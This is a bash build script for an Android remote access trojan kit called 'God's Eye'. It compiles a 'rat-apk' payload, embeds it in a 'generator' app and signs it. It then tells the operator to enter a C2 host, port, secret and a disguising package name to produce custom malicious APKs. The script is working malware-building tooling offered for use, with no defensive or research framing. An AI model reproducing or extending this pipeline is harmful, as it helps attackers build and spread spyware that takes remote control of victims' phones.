#!/usr/bin/env bash
# ============================================================
# God's Eye — Build Pipeline
# Run this on your machine (needs JDK 17 + Android SDK set up)
# ANDROID_HOME must point to your SDK root.
#
# Usage:  bash build_pipeline.sh
# ============================================================
set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

RAT_DIR="$SCRIPT_DIR/rat-apk"
GEN_DIR="$SCRIPT_DIR/generator"
ASSET_DST="$GEN_DIR/app/src/main/assets/base.apk"
KEYSTORE="$GEN_DIR/app/src/main/assets/debug.keystore"

# ── Bootstrap the Gradle wrapper jar if missing (git does not track it) ──
ensure_wrapper() {
    local dir="$1"
    if [ -f "$dir/gradle/wrapper/gradle-wrapper.jar" ]; then return; fi
    echo "==> Bootstrapping Gradle wrapper for $(basename "$dir")"
    if command -v gradle >/dev/null 2>&1; then
        (cd "$dir" && gradle wrapper --gradle-version 8.7 --distribution-type bin)
    elif command -v curl >/dev/null 2>&1; then
        curl -fsSL -o "$dir/gradle/wrapper/gradle-wrapper.jar" \
            https://raw.githubusercontent.com/gradle/gradle/v8.7.0/gradle/wrapper/gradle-wrapper.jar
        chmod +x "$dir/gradlew"
    else
        echo "[ERR] gradle-wrapper.jar missing and neither gradle nor curl is available."
        exit 1
    fi
}

# ── On-device signing keystore (gitignored; generated locally/CI) ──
ensure_keystore() {
    if [ -f "$KEYSTORE" ]; then return; fi
    echo "==> Generating debug.keystore for on-device APK signing"
    mkdir -p "$(dirname "$KEYSTORE")"
    keytool -genkeypair \
        -keystore "$KEYSTORE" \
        -alias androiddebugkey \
        -keypass android \
        -storepass android \
        -keyalg RSA \
        -keysize 2048 \
        -validity 10000 \
        -dname "CN=Android Debug,O=Android,C=US"
}

ensure_wrapper "$RAT_DIR"
ensure_wrapper "$GEN_DIR"
ensure_keystore

echo "==> [1/3] Building rat-apk release (unsigned)…"
cd "$RAT_DIR"
chmod +x gradlew 2>/dev/null || true
./gradlew assembleRelease --no-daemon --stacktrace

APK_SRC="$RAT_DIR/app/build/outputs/apk/release/app-release-unsigned.apk"
if [ ! -f "$APK_SRC" ]; then
    # Some AGP versions produce this name instead
    APK_SRC="$RAT_DIR/app/build/outputs/apk/release/app-release.apk"
fi
if [ ! -f "$APK_SRC" ]; then
    echo "[ERR] Release APK not found after build. Check Gradle output above."
    exit 1
fi

echo "==> [2/3] Copying base.apk into generator assets…"
mkdir -p "$(dirname "$ASSET_DST")"
cp "$APK_SRC" "$ASSET_DST"
echo "      Copied: $APK_SRC"
echo "      To:     $ASSET_DST"
echo "      Size:   $(du -h "$ASSET_DST" | cut -f1)"

echo "==> [3/3] Building generator APK…"
cd "$GEN_DIR"
chmod +x gradlew 2>/dev/null || true
./gradlew assembleDebug --no-daemon --stacktrace

GEN_APK="$GEN_DIR/app/build/outputs/apk/debug/app-debug.apk"
echo ""
echo "✅ Done!"
echo "   Generator APK : $GEN_APK"
echo "   Install with  : adb install -r \"$GEN_APK\""
echo ""
echo "   On the generator device:"
echo "   1. Enter C2 host, port, secret, label, package name"
echo "   2. Tap BUILD APK"
echo "   3. Grab the APK from Downloads"
